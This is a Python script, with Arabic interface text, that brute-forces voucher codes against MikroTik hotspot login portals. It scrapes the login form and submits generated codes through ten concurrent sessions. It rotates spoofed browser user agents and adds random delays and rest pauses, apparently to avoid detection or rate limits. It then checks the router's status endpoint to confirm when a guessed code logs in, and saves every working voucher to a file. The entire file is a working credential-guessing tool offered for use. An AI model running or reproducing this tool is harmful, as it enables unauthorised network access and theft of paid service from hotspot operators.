#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════╗
║  Smart MikroTik Voucher Finder — V14 (النهائي)              ║
╚══════════════════════════════════════════════════════════════╝
"""

import os, re, sys, json, time, random, asyncio, sqlite3, contextlib
from urllib.parse import urljoin, urlparse
from datetime import datetime

def _install(pkg):
    try:
        __import__(pkg)
    except ImportError:
        print(f"[*] تثبيت: {pkg} ...")
        os.system(f"{sys.executable} -m pip install {pkg}")

for _p in ("aiohttp", "bs4", "colorama"):
    _install(_p)

import aiohttp
from bs4 import BeautifulSoup
from colorama import Fore, Style, init
init(autoreset=True)


# ==================== الإعدادات ====================
STATUS_PATH          = "/status?var=callBack"
DEFAULT_TARGET       = ""
DEFAULT_PREFIX       = ""
DEFAULT_SUFFIX       = ""
DEFAULT_VAR_DIGITS   = 4
DEFAULT_MAX_ATTEMPTS = 10000

MAX_CONCURRENT   = 10
REQUEST_TIMEOUT  = 15
STATUS_TIMEOUT   = 3
RETRY_ATTEMPTS   = 1
RETRY_DELAY      = 0.5
DELAY_MIN        = 0.5
DELAY_MAX        = 1.2
BATCH_SIZE       = 50
BATCH_REST       = 5

RAPID_CHECKS = [0.0, 0.15, 0.4]
FRESH_UPTIME_SECONDS = 15
DEBUG_FIRST_N = 2

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; SM-A515F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
]


def is_logged_in(value):
    if isinstance(value, bool):
        return value
    return str(value).strip().lower() in ("yes", "true", "1", "on")


def status_is_active(st):
    if not st or not isinstance(st, dict):
        return False
    if not is_logged_in(st.get("logged_in")):
        return False
    ip = str(st.get("ip", "")).strip()
    uptime = str(st.get("uptime", "")).strip()
    user = str(st.get("username", "")).strip()
    if user and user not in ("-", "N/A"):
        return True
    if ip and ip != "-" and uptime and uptime not in ("-", ""):
        return True
    return False


def get_status_username(st):
    if not st:
        return None
    user = str(st.get("username", "")).strip()
    if user and user not in ("-", "N/A", "---", ""):
        return user
    return None


def parse_uptime_seconds(s):
    if not s:
        return -1
    m = re.match(r'(?:(\d+)d)?(?:(\d+)h)?(?:(\d+)m)?(?:(\d+)s)?$', str(s).strip())
    if not m:
        return -1
    d = int(m.group(1) or 0)
    h = int(m.group(2) or 0)
    mi = int(m.group(3) or 0)
    sec = int(m.group(4) or 0)
    return d * 86400 + h * 3600 + mi * 60 + sec


def human_bytes(n):
    try:
        v = float(n)
    except (TypeError, ValueError):
        return "0 B"
    units = ["B", "KB", "MB", "GB", "TB"]
    i = 0
    while v >= 1024 and i < len(units) - 1:
        v /= 1024.0
        i += 1
    return f"{v:.2f} {units[i]}"


def safe_json(text):
    if not text:
        return None
    try:
        return json.loads(text)
    except Exception:
        pass
    s, e = text.find("{"), text.rfind("}")
    if s != -1 and e > s:
        try:
            return json.loads(text[s:e + 1])
        except Exception:
            return None
    return None


def clean_url(raw):
    raw = raw.strip()
    if not raw:
        return DEFAULT_TARGET
    if not raw.lower().startswith(("http://", "https://")):
        raw = "http://" + raw
    raw = re.sub(r"/ilogin", "/login", raw, flags=re.IGNORECASE)
    raw = raw.split("#")[0].split("?")[0]
    return raw


def sanitize_name(name):
    name = name.strip()
    if not name:
        return ""
    name = re.sub(r"[^A-Za-z0-9._-]", "_", name)
    name = re.sub(r"[._-]{2,}", "_", name)
    return name.strip("._-") or ""


class Database:
    def __init__(self, path):
        self.conn = sqlite3.connect(path)
        self.conn.execute("""
            CREATE TABLE IF NOT EXISTS attempted (
                number TEXT PRIMARY KEY,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        self.conn.commit()
        self._cache = set()
        for row in self.conn.execute("SELECT number FROM attempted"):
            self._cache.add(row[0])

    def add(self, v):
        if v in self._cache:
            return
        self._cache.add(v)
        with contextlib.suppress(Exception):
            self.conn.execute("INSERT OR IGNORE INTO attempted(number) VALUES (?)", (v,))
            self.conn.commit()

    def exists(self, v):
        return v in self._cache

    def count(self):
        return len(self._cache)

    def close(self):
        with contextlib.suppress(Exception):
            self.conn.close()


class Finder:
    def __init__(self, start_url, network_name, prefix, suffix, var_digits, max_attempts):
        self.raw_url = clean_url(start_url).rstrip("/")
        parsed = urlparse(self.raw_url)
        self.router_host = parsed.hostname or "t.net"
        self.scheme = parsed.scheme or "http"
        self.base = f"{self.scheme}://{self.router_host}"

        if network_name:
            slug = sanitize_name(network_name)
        else:
            slug = sanitize_name(self.router_host) or "default"
        self.network_slug = slug
        self.db_file = f"history_{slug}.db"
        self.output_file = f"valid_{slug}.txt"

        self.prefix = prefix
        self.suffix = suffix
        self.var_digits = var_digits
        self.max_attempts = max_attempts

        self.db = Database(self.db_file)
        self.login_url = f"{self.base}/login"
        self.form_data_template = {}
        self.sessions = {}
        self.result_lock = asyncio.Lock()

        self.total_attempts = self.db.count()
        self.error_count = 0
        self.start_time = None
        self.stop_event = asyncio.Event()
        self.found_voucher = None
        self.current_voucher = None
        self.last_status = {}
        self.status_lock = asyncio.Lock()
        self.debug_count = 0
        self.since_rest = 0

        self.queue = asyncio.Queue(maxsize=MAX_CONCURRENT * 5)
        self.workers = []

    async def init_session(self):
        for i in range(MAX_CONCURRENT):
            connector = aiohttp.TCPConnector(
                limit=4, limit_per_host=4,
                ttl_dns_cache=300, ssl=False,
            )
            cookie_jar = aiohttp.CookieJar(unsafe=True)
            self.sessions[i] = aiohttp.ClientSession(
                connector=connector,
                timeout=aiohttp.ClientTimeout(total=REQUEST_TIMEOUT),
                cookie_jar=cookie_jar,
            )

    async def close_session(self):
        for s in self.sessions.values():
            if s:
                with contextlib.suppress(Exception):
                    await s.close()
        self.sessions.clear()
        self.db.close()

    def _ua(self):
        return random.choice(USER_AGENTS)

    async def _get_with_retry(self, url, wid=0, **kwargs):
        last_exc = None
        for attempt in range(RETRY_ATTEMPTS):
            try:
                kwargs["headers"] = {"User-Agent": self._ua(), **kwargs.get("headers", {})}
                async with self.sessions[wid].get(url, ssl=False, **kwargs) as resp:
                    text = await resp.text()
                    return resp, text
            except Exception as e:
                last_exc = e
                if attempt < RETRY_ATTEMPTS - 1:
                    await asyncio.sleep(RETRY_DELAY)
        raise last_exc if last_exc else RuntimeError("unknown")

    async def _post_with_retry(self, url, wid=0, **kwargs):
        last_exc = None
        for attempt in range(RETRY_ATTEMPTS):
            try:
                kwargs["headers"] = {"User-Agent": self._ua(), **kwargs.get("headers", {})}
                async with self.sessions[wid].post(url, ssl=False, **kwargs) as resp:
                    code = resp.status
                    location = resp.headers.get("Location", "")
                    body = await resp.text()
                    return code, location, body
            except Exception as e:
                last_exc = e
                if attempt < RETRY_ATTEMPTS - 1:
                    await asyncio.sleep(RETRY_DELAY)
        raise last_exc if last_exc else RuntimeError("unknown")

    async def get_status_raw(self, wid=0):
        url = f"{self.base}{STATUS_PATH}"
        try:
            resp, text = await self._get_with_retry(
                url, wid=wid,
                timeout=aiohttp.ClientTimeout(total=STATUS_TIMEOUT),
                allow_redirects=False,
                headers={
                    "Accept": "application/json, text/plain, */*",
                    "X-Requested-With": "XMLHttpRequest",
                    "Cache-Control": "no-cache",
                },
            )
            return safe_json(text), text
        except Exception as e:
            return None, f"EXC: {e}"

    async def get_status(self, wid=0):
        data, _ = await self.get_status_raw(wid=wid)
        return data

    def _save_result(self, voucher, status):
        line = (
            f"[{datetime.now()}] Voucher: {voucher} | "
            f"IP: {status.get('ip','-')} | "
            f"Uptime: {status.get('uptime','-')} | "
            f"Left: {status.get('session_time_left','-')} | "
            f"RX: {human_bytes(status.get('bytes_in',0))} | "
            f"TX: {human_bytes(status.get('bytes_out',0))}\n"
        )
        with open(self.output_file, "a", encoding="utf-8") as f:
            f.write(line)

    def _print_found(self, voucher, status):
        print(f"\n{Fore.GREEN}{Style.BRIGHT}{'═' * 62}")
        print(f"{Fore.GREEN}{Style.BRIGHT}   ✅  تم إيجاد كرت صحيح!")
        print(f"{Fore.GREEN}{Style.BRIGHT}{'═' * 62}")
        print(f"{Fore.GREEN}   🎫  الكرت         : {Style.BRIGHT}{voucher}")
        print(f"{Fore.GREEN}   🌐  IP            : {status.get('ip','-')}")
        print(f"{Fore.GREEN}   ⏱   Uptime        : {status.get('uptime','-')}")
        print(f"{Fore.GREEN}{Style.BRIGHT}{'═' * 62}")

    async def extract_form(self):
        candidates = [self.raw_url, f"{self.base}/", f"{self.base}/index.html",
                      f"{self.base}/login.html", f"{self.base}/login"]

        print(f"{Fore.YELLOW}[*] البحث عن نموذج الدخول...")
        found = None
        for url in candidates:
            try:
                resp, html = await self._get_with_retry(url, wid=0, allow_redirects=True)
                if resp.status != 200:
                    continue
                final = str(resp.url)
                soup = BeautifulSoup(html, "html.parser")
                form = soup.find("form")
                if form:
                    found = (final, form)
                    break
            except Exception:
                pass

        if not found:
            return False

        final_url, form = found
        for inp in form.find_all("input"):
            if inp.get("name"):
                self.form_data_template[inp["name"]] = inp.get("value", "")

        self.form_data_template.setdefault("username", "")
        self.form_data_template.setdefault("password", "")
        self.form_data_template.setdefault("popup", "true")
        self.form_data_template["dst"] = self.base + "/"
        return True

    def generate_voucher(self):
        max_val = 10 ** self.var_digits - 1
        if self.db.count() >= (max_val + 1):
            return None
        for _ in range(50):
            num = random.randint(0, max_val)
            v = f"{self.prefix}{str(num).zfill(self.var_digits)}{self.suffix}"
            if not self.db.exists(v):
                self.db.add(v)
                return v
        for num in range(max_val + 1):
            v = f"{self.prefix}{str(num).zfill(self.var_digits)}{self.suffix}"
            if not self.db.exists(v):
                self.db.add(v)
                return v
        return None

    async def producer(self):
        sent = 0
        while sent < self.max_attempts and not self.stop_event.is_set():
            v = self.generate_voucher()
            if v is None:
                break
            await self.queue.put(v)
            sent += 1
        await self.queue.put(None)

    async def try_login(self, voucher, wid=0, debug=False):
        before = await self.get_status(wid=wid)
        before_active = status_is_active(before)
        before_uptime_str = str(before.get("uptime", "")).strip() if before else ""
        before_uptime = parse_uptime_seconds(before_uptime_str)

        try:
            self.sessions[wid].cookie_jar.update_cookies(
                {"username": voucher, "password": ""},
                response_url=aiohttp.client.URL(self.base + "/")
            )
        except Exception:
            pass

        data = self.form_data_template.copy()
        data["username"] = voucher
        data["password"] = ""
        data["dst"] = self.base + "/"

        code1, loc1 = 0, ""
        try:
            code1, loc1, _ = await self._post_with_retry(
                self.login_url, wid=wid, data=data, allow_redirects=False,
                headers={
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Referer": self.raw_url,
                    "Origin": self.base,
                },
            )
        except Exception:
            pass

        for i, wait in enumerate(RAPID_CHECKS):
            if i > 0:
                await asyncio.sleep(wait - RAPID_CHECKS[i - 1])
            st = await self.get_status(wid=wid)
            if not st:
                continue

            u = get_status_username(st)
            now_active = status_is_active(st)
            now_uptime = parse_uptime_seconds(str(st.get("uptime", "")))

            if u and u == voucher:
                return True, st

            if now_active:
                if before_uptime > 30 and 0 <= now_uptime <= FRESH_UPTIME_SECONDS:
                    return True, st
                if not before_active and now_uptime >= 0 and now_uptime <= FRESH_UPTIME_SECONDS:
                    return True, st

            if now_active and not before_active:
                return True, st

        try:
            get_url = f"{self.base}/login?username={voucher}&password=&dst={self.base}/"
            resp, _ = await self._get_with_retry(
                get_url, wid=wid, allow_redirects=False,
                headers={"Referer": self.raw_url},
            )
        except Exception:
            pass

        await asyncio.sleep(0.4)
        st = await self.get_status(wid=wid)
        if st and status_is_active(st):
            u = get_status_username(st)
            if u and u == voucher:
                return True, st
            now_uptime = parse_uptime_seconds(str(st.get("uptime", "")))
            if before_uptime > 30 and 0 <= now_uptime <= FRESH_UPTIME_SECONDS:
                return True, st
            if not before_active and 0 <= now_uptime <= FRESH_UPTIME_SECONDS:
                return True, st

        return False, None

    async def worker(self, wid):
        with contextlib.suppress(Exception):
            await self._get_with_retry(self.raw_url, wid=wid)

        while not self.stop_event.is_set():
            try:
                voucher = await asyncio.wait_for(self.queue.get(), timeout=0.5)
            except asyncio.TimeoutError:
                continue

            if voucher is None:
                self.queue.task_done()
                break

            self.current_voucher = voucher
            self.debug_count += 1
            is_debug = self.debug_count <= DEBUG_FIRST_N

            await asyncio.sleep(random.uniform(DELAY_MIN, DELAY_MAX))

            async with self.status_lock:
                self.since_rest += 1
                need_rest = self.since_rest >= BATCH_SIZE
                if need_rest:
                    self.since_rest = 0

            if need_rest:
                await asyncio.sleep(BATCH_REST)

            self.total_attempts += 1

            success, status = await self.try_login(voucher, wid=wid, debug=is_debug)

            if success:
                async with self.result_lock:
                    if self.found_voucher is not None:
                        self.queue.task_done()
                        return
                    self.found_voucher = voucher
                    if isinstance(status, dict):
                        self.last_status = status
                    self._save_result(voucher, self.last_status or {})
                    self._print_found(voucher, self.last_status or {})
                    self.stop_event.set()
                    while not self.queue.empty():
                        with contextlib.suppress(Exception):
                            self.queue.get_nowait()
                            self.queue.task_done()
                self.queue.task_done()
                return

            self.queue.task_done()

    async def ui_reporter(self):
        while not self.stop_event.is_set():
            await asyncio.sleep(0.3)

    async def shutdown(self):
        self.stop_event.set()
        for t in self.workers:
            if not t.done():
                t.cancel()
        with contextlib.suppress(asyncio.CancelledError):
            await asyncio.gather(*self.workers, return_exceptions=True)
        await self.close_session()

    async def run(self):
        await self.init_session()

        init_status, _ = await self.get_status_raw(wid=0)

        if init_status and isinstance(init_status, dict):
            if status_is_active(init_status):
                uname = get_status_username(init_status)
                if uname:
                    self._save_result(uname, init_status)
                    self._print_found(uname, init_status)
                    try:
                        c = input("هل تريد البحث عن كرت آخر؟ (y/N): ").strip().lower()
                    except (EOFError, KeyboardInterrupt):
                        c = "n"
                    if c != "y":
                        await self.close_session()
                        return
                else:
                    try:
                        input()
                    except (EOFError, KeyboardInterrupt):
                        pass
                    await asyncio.sleep(2)

        if not await self.extract_form():
            await self.close_session()
            return

        self.start_time = time.time()

        producer_task = asyncio.create_task(self.producer())
        ui_task = asyncio.create_task(self.ui_reporter())
        self.workers = [asyncio.create_task(self.worker(i)) for i in range(MAX_CONCURRENT)]

        try:
            await self.stop_event.wait()
        except KeyboardInterrupt:
            pass
        finally:
            await self.shutdown()
            for t in [producer_task, ui_task] + self.workers:
                if not t.done():
                    t.cancel()
            with contextlib.suppress(asyncio.CancelledError):
                await asyncio.gather(producer_task, ui_task, *self.workers, return_exceptions=True)
